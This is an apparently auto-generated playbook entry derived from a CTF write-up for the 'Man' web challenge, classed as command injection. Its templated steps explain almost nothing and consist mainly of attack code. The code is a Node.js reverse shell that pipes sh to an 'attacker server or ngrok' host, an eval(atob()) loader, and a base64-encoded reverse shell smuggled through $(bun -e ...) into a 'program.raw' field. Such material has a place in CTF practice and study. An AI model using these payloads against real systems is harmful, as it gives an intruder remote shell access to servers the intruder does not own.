# Man

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-72CDCB9625F4F513`
> Repository: norske-nokkelsnikere/nns-ctf-2025
> Original path: challenges/web/man/writeup/writeup.md
> Source: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/web/man/writeup/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** Nns CTF 2025
**Difficulty:** 

## Description

Public nns ctf 2025 write-up for Man.

## Concept

Reproduce the documented solution for Man and recover the flag.

## Objective

Reproduce the documented solution for Man and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

strings

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```js
(function () {
  const sh = child_process.spawn('sh', []);
  const client = new net.Socket();
  client.connect(1337, 'attacker server or ngrok', function () {
    client.pipe(sh.stdin);
    sh.stdout.pipe(client);
    sh.stderr.pipe(client);
  });
  return /a/;
})();
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```js
eval(atob('[base64 encoded revshell]'));
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```js
{
  program: {
    raw: `$(bun -e 'eval(atob("KGZ1bmN0aW9uICgpIHsNCiAgY29uc3Qgc2ggPSBjaGlsZF9wcm9jZXNzLnNwYXduKCdzaCcsIFtdKTsNCiAgY29uc3QgY2xpZW50ID0gbmV3IG5ldC5Tb2NrZXQoKTsNCiAgY2xpZW50LmNvbm5lY3QoMTMzNywgJ2xvY2FsaG9zdCcsIGZ1bmN0aW9uICgpIHsNCiAgICBjbGllbnQucGlwZShzaC5zdGRpbik7DQogICAgc2guc3Rkb3V0LnBpcGUoY2xpZW50KTsNCiAgICBzaC5zdGRlcnIucGlwZShjbGllbnQpOw0KICB9KTsNCiAgcmV0dXJuIC9hLzsNCn0pKCk7"))')`,
  },
}
```

## Source

- Repository: `norske-nokkelsnikere/nns-ctf-2025`
- Path: `challenges/web/man/writeup/writeup.md`
- Commit: `809215777309f17e658dcace45992410ed3f9883`
- URL: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/web/man/writeup/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
